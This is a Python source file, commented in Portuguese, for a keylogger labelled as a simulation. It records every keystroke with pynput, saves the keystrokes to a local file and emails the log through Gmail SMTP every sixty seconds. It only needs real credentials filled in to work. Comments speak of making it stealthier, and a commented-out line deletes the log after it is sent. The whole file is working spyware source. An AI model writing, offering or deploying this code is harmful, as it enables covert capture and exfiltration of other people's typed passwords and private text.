import os
import time
import smtplib
from email.mime.text import MIMEText
from pynput import keyboard

# --- Configurações ---
LOG_FILE = "keylog.txt"
EMAIL_ADDRESS = "seu_email@exemplo.com"  # Substitua pelo seu e-mail de teste
EMAIL_PASSWORD = "sua_senha_de_app"      # Substitua pela sua senha de app/token
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587
REPORT_INTERVAL = 60  # Enviar log a cada 60 segundos (simulação)

# Variável para armazenar as teclas capturadas
keys_logged = []

def on_press(key):
    """Função chamada quando uma tecla é pressionada."""
    global keys_logged
    try:
        # Caracteres normais
        keys_logged.append(key.char)
    except AttributeError:
        # Teclas especiais (Shift, Ctrl, Alt, etc.)
        if key == keyboard.Key.space:
            keys_logged.append(" ")
        elif key == keyboard.Key.enter:
            keys_logged.append("\n[ENTER]\n")
        elif key == keyboard.Key.tab:
            keys_logged.append("[TAB]")
        elif key == keyboard.Key.backspace:
            keys_logged.append("[BACKSPACE]")
        else:
            keys_logged.append(f"[{key.name.upper()}]")

def write_log(keys):
    """Escreve as teclas capturadas no arquivo de log."""
    log_content = "".join(keys)
    with open(LOG_FILE, "a") as f:
        f.write(log_content)
    # Limpa o buffer após escrever no arquivo
    keys.clear()
    print(f"Log escrito em {LOG_FILE}")

def send_email(subject, body, to_email):
    """Envia o arquivo de log por e-mail (simulação)."""
    if EMAIL_ADDRESS == "seu_email@exemplo.com":
        print("\n[ALERTA DE CONFIGURAÇÃO] Por favor, substitua EMAIL_ADDRESS e EMAIL_PASSWORD no script.")
        print("Simulação de envio de e-mail: E-mail não enviado devido a credenciais padrão.")
        return

    try:
        msg = MIMEText(body)
        msg['Subject'] = subject
        msg['From'] = EMAIL_ADDRESS
        msg['To'] = to_email

        with smtplib.SMTP(SMTP_SERVER, SMTP_PORT) as server:
            server.starttls()  # Inicia a criptografia TLS
            server.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
            server.sendmail(EMAIL_ADDRESS, to_email, msg.as_string())
        print(f"Log enviado com sucesso para {to_email}")
    except Exception as e:
        print(f"Erro ao enviar e-mail: {e}")
        print("Verifique se as configurações de SMTP e as credenciais estão corretas.")

def run_keylogger_simulation():
    """Executa a simulação de keylogger."""
    print("--- SIMULAÇÃO DE KEYLOGGER INICIADA ---")
    print(f"Capturando teclas e salvando em {LOG_FILE}. Envio de e-mail a cada {REPORT_INTERVAL} segundos (simulado).")
    print("Pressione Ctrl+C para parar a simulação.")
    
    # Inicializa o listener do teclado
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    
    last_report_time = time.time()
    
    try:
        while True:
            # Torna-o mais furtivo (simulação de loop infinito em background)
            time.sleep(1) 
            
            current_time = time.time()
            
            # Verifica se é hora de enviar o log
            if current_time - last_report_time >= REPORT_INTERVAL:
                if keys_logged:
                    write_log(keys_logged)
                    
                    # Simulação de envio
                    with open(LOG_FILE, "r") as f:
                        log_content = f.read()
                    
                    send_email("Keylogger Report", log_content, EMAIL_ADDRESS)
                    
                    # Limpa o arquivo de log após o envio (simulação de furtividade)
                    # os.remove(LOG_FILE) 
                    
                    last_report_time = current_time
                
    except KeyboardInterrupt:
        print("\nSimulação de Keylogger encerrada pelo usuário.")
        listener.stop()
        # Garante que qualquer log restante seja escrito
        if keys_logged:
            write_log(keys_logged)

if __name__ == "__main__":
    # Muda para o diretório do keylogger para garantir que o log seja salvo lá
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    run_keylogger_simulation()
